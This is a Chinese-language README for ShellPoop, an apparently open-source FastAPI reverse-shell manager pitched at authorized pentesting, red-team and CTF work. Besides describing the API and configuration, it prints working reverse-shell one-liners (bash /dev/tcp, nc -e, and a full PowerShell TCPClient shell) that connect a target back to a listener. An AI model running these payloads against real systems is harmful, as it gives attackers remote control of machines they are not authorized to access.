# ShellPoop 🐚

一个轻量级的 **反弹 shell 管理器**，用于在授权的渗透测试 / 红队 / CTF 场景中统一创建、监控并交互多个反弹 shell。基于 Python + FastAPI + uv 构建，提供干净的 **REST API** 和开箱即用的 **WebUI**。

> ⚠️ 仅用于你有权测试的系统。请勿用于未经授权的目标。

## 特性

- **RESTful `/shell` 资源**：创建、查询、执行、删除，一套动词搞定。
- **自动端口分配**：从端口池中为每个 shell 分配监听端口，返回 `ip:port`。
- **连接状态监控**：实时查看每个 shell 是否已连接、目标主机 IP 等。
- **命令行交互**：`POST /shell/{id}/exec` 发送命令并返回输出；`GET /shell/{id}/output` 持续轮询输出。
- **简单 WebUI**：浏览器内可视化创建 / 管理 / 交互终端。
- **uv 管理**：一条命令装依赖、一条命令跑起来。

## 快速开始

```bash
# 1. 安装依赖（创建 .venv）
uv sync

# 2. 启动服务
uv run shellpoop
# 或：uv run uvicorn app.main:app --host 0.0.0.0 --port 8000
```

启动后：

- **WebUI**： http://127.0.0.1:8000/
- **REST API**： http://127.0.0.1:8000/shell

## 使用流程

1. **创建一个 shell**（服务器端分配端口）：

   ```bash
   curl -X POST http://127.0.0.1:8000/shell
   # => {"id":"ab12cd34ef56","endpoint":"192.168.1.10:20001",
   #     "connect_command":"bash -i >& /dev/tcp/192.168.1.10/20001 0>&1", ...}
   ```

2. **在目标上执行反弹命令**（拿到上面的 `endpoint` / `connect_command`）：

   ```bash
   bash -i >& /dev/tcp/192.168.1.10/20001 0>&1
   ```

   其它常见方式：

   ```bash
   # netcat
   nc 192.168.1.10 20001 -e /bin/bash
   # 或 (Linux) nc 192.168.1.10 20001 -e /bin/sh
   # Windows PowerShell
   $client = New-Object System.Net.Sockets.TCPClient('192.168.1.10',20001);$stream=$client.GetStream();[byte[]]$bytes=0..65535|%{0};while(($i=$stream.Read($bytes,0,$bytes.Length)) -ne 0){;$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&1 | Out-String );$sendback2=$sendback+'PS '+(pwd).Path+'> ';$sendbyte=([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
   ```

3. **查看状态**：

   ```bash
   curl http://127.0.0.1:8000/shell
   ```

4. **执行命令 / 交互**：

   ```bash
   # 单条命令（等待输出）
   curl -X POST http://127.0.0.1:8000/shell/ab12cd34ef56/exec \
        -H 'Content-Type: application/json' \
        -d '{"cmd":"id","timeout":5}'

   # 持续拉取新输出（配合 exec 做实时交互）
   curl http://127.0.0.1:8000/shell/ab12cd34ef56/output
   ```

5. **删除会话**（释放端口）：

   ```bash
   curl -X DELETE http://127.0.0.1:8000/shell/ab12cd34ef56
   ```

## 配置

通过项目根目录的 **`.env`** 文件配置（或直接使用环境变量）。复制模板并按需修改：

```bash
cp .env.example .env
```

优先级：**已存在的环境变量 > `.env` > 内置默认值**。

| 变量 | 默认值 | 说明 |
|------|--------|------|
| `SHELLPOOP_HOST` | `0.0.0.0` | HTTP 服务监听地址 |
| `SHELLPOOP_PORT` | `8000` | HTTP 服务端口 |
| `SHELLPOOP_LISTEN_HOST` | `0.0.0.0` | 反弹 shell 监听绑定地址 |
| `SHELLPOOP_PORT_MIN` / `MAX` | `20000` / `21000` | 反弹 shell 端口池范围 |
| `SHELLPOOP_ADVERTISE_HOST` | 自动探测本机 IP | 返回给目标连接的对外 IP（公网/NAT 场景请显式设置） |
| `SHELLPOOP_SESSION_KEEPALIVE` | `3600` | 交互超时（秒） |
| `SHELLPOOP_API_KEY` | 空（不认证） | API 密钥；设置后所有 API 需携带该密钥 |

## API 密钥认证

在 `.env` 中设置 `SHELLPOOP_API_KEY` 后，即启用 API 密钥认证（未设置则不启用，完全向后兼容）。

```bash
# 生成一个随机密钥
python3 -c "import secrets; print(secrets.token_urlsafe(32))"
# SHELLPOOP_API_KEY=生成的密钥
```

启用后所有受保护请求需在请求头中携带密钥：

```bash
curl -H "Authorization: Bearer $(cat /path/to/key)" http://127.0.0.1:8000/shell
# 或
curl -H "X-API-Key: my-key" http://127.0.0.1:8000/shell
```

- 未带密钥或密钥错误 → 返回 `401`（`WWW-Authenticate: Bearer`）。
- **WebUI**：启用认证后会自动弹出登录页；登录后密钥保存在浏览器 localStorage，并提供「登出」按钮清除。
- 校验使用 `secrets.compare_digest`，避免时序侧信道。
- **反向 shell 监听端口本身不走 HTTP 认证**——任何能连到该端口的 TCP 客户端都可以建立 shell。如需在网络层限制，请用防火墙只允许特定来源 IP 访问端口池。

## 目录结构

```
.
├── pyproject.toml          # uv 项目定义与依赖
├── README.md
├── docs/
│   └── DEVELOPMENT.md      # 二次开发文档
└── app/
    ├── __init__.py
    ├── config.py           # 配置（环境变量）
    ├── manager.py          # 会话管理器（端口分配 / 生命周期）
    ├── session.py          # 单个反弹 shell 会话（监听 / 读写）
    ├── main.py             # FastAPI 入口（REST API + WebUI）
    └── static/
        └── index.html      # 简单 WebUI
```

## REST API 一览

| 方法 | 路径 | 说明 |
|------|------|------|
| `POST` | `/shell` | 创建新的 shell，返回 `ip:port` |
| `PUT` | `/shell/{id}` | 以指定 id 创建（幂等，CREATE 语义） |
| `GET` | `/shell` | 列出所有 shell（含状态） |
| `GET` | `/shell/{id}` | 查询单个 shell 状态 |
| `POST` | `/shell/{id}/exec` | 执行命令并返回输出 |
| `GET` | `/shell/{id}/output` | 拉取待处理输出（增量轮询） |
| `DELETE` | `/shell/{id}` | 删除并关闭 shell |
| `GET` | `/status` | 兼容别名，等价于 `GET /shell` |
| `POST` | `/login` | 校验 API 密钥（WebUI 登录用） |
| `GET` | `/auth` | 查询是否启用了认证 |

详见 [docs/DEVELOPMENT.md](docs/DEVELOPMENT.md)。
